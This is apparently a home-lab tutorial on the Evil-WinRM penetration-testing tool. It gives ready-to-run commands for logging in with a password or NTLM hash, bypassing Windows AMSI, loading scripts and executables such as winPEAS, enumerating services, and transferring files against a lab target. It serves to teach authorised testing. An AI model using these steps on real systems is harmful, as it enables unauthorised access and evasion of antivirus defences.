# Evil-WinRM Writeup

> **Lab setup:** This was performed in an isolated home lab using a Kali Linux VM as the attacker machine and a Windows 10 VM as the victim, both running locally on the same physical machine with no connection to any external network. The IP address, hostname and username below are from that lab and are not in use anywhere today, as the VMs have since been deleted. Full screenshots are in the accompanying PDF. Originally written in 2023; command syntax may vary slightly on current tool versions.

## What is Evil-WinRM?

Evil-WinRM is a penetration testing tool that exploits the Windows Remote Management (WinRM) service to gain authorised access to a remote Windows system. It takes advantage of weak configurations in the WinRM service to establish a remote shell session on a target Windows machine, allowing an attacker (or a tester, in an authorised engagement) to perform administrative tasks and run scripts.

It's open-source, written in Ruby, and supports several features:
- Remote login with a plain-text password
- SSL-encrypted login
- Login using an NTLM hash instead of a password
- File transfer (upload/download)
- Logging sessions to the base machine
- And more

Originally written by the Hackplayers team. Repo: https://github.com/Hackplayers/evil-winrm

## Why "Evil"?

Evil-WinRM isn't inherently malicious. It's commonly used by ethical hackers and security professionals to assess the security of Windows systems and identify vulnerabilities. WinRM itself is a legitimate Windows feature for remote management and administration. The "evil" name reflects that the same capability can be abused by a malicious actor for unauthorised access.

## Installation

Install directly as a Ruby gem (dependencies install automatically):
```
gem install evil-winrm
```

Or clone and install dependencies manually:
```
sudo gem install winrm winrm-fs stringio logger fileutils
git clone https://github.com/HackPlayers/evil-winrm.git
cd evil-winrm && ruby evil-winrm.rb -i 172.16.2.130 -u sneha -p sneha123
```

Useful flags:
- `-s` : path to a directory of PowerShell scripts
- `-e` : path to a directory of executables
- `-h` / `--help` : list all options

## Checking the service is reachable

Evil-WinRM only works if the WinRM service is enabled on the target. Confirm the default WinRM ports (5985, 5986) are open with nmap:
```
nmap -p 5985,5986 172.16.2.130
```
If both ports show open, the WinRM service is enabled and reachable.

## Logging in

**Plain-text password:**
```
evil-winrm -i 172.16.2.130 -u sneha -p sneha123
```

**Using an NTLM hash instead of a password:**
```
evil-winrm -i 172.16.2.130 -u sneha -H DFBE70A7E5CC19A398EBF1B96859CE5D
```

**With SSL enabled** (encrypts the connection):
```
evil-winrm -i 172.16.2.130 -u sneha -p sneha123 -S
```

Once connected, type `menu` to see all available functions.

## Loading a PowerShell script

Evil-WinRM can load scripts from the attacker machine directly into memory on the target, using `-s` with the path to the script's directory:
```
evil-winrm -i 172.16.2.130 -u sneha -p sneha123 -s <path_to_script_dir>
```

Windows Defender's AMSI (AntiMalware Scan Interface) can block script execution, so Evil-WinRM includes a bypass. Inside the session:
```
Bypass-4MSI
<script_name>.ps1
menu
```
This patches AMSI for the session, loads the script, and `menu` then shows the newly available functions from that script (e.g. PowerView.ps1 adds domain-enumeration functions).

## Logging the session

The `-l` flag saves a log of the session to the attacker machine, in `/root/evil-winrm-logs/` by default:
```
evil-winrm -i 172.16.2.130 -u sneha -p sneha123 -l
```
Useful as a record of exactly what was run and when, which matters for keeping clean documentation of an authorised test.

## Running executables

Evil-WinRM can run `.exe` binaries stored on the attacker machine against the target, using `-e` to specify the executable's directory, then `Invoke-Binary` from the menu:
```
evil-winrm -i 172.16.2.130 -u sneha -p sneha123 -e <path_to_exe_dir>
Bypass-4MSI
menu
Invoke-Binary <path_to_exe>/winPEASx64.exe
```
`winPEAS` is a well-known Windows privilege-escalation enumeration script; it audits the target and reports possible misconfigurations and vulnerabilities (system info, environment variables, user/group info, and more).

## Service enumeration

Some post-exploitation tools don't surface running service names clearly. Evil-WinRM's `services` menu option lists all services running on the compromised target:
```
menu
services
```

## File transfer

**Upload** a file from the attacker machine to the target:
```
upload <local_path>/file.txt
```

**Download** a file from the target back to the attacker machine:
```
download <remote_filename> <local_destination_path>
```

Both can be verified with `ls` on either machine before and after the transfer.

## Conclusion

This covered the main features of Evil-WinRM: initial access via plain-text password or hash, SSL, AMSI bypass and script loading, logging, running executables, service enumeration, and file transfer. It's a useful post-exploitation tool once WinRM-based access to a Windows target has been obtained, and is only intended for authorised testing on systems you own or have explicit permission to test.
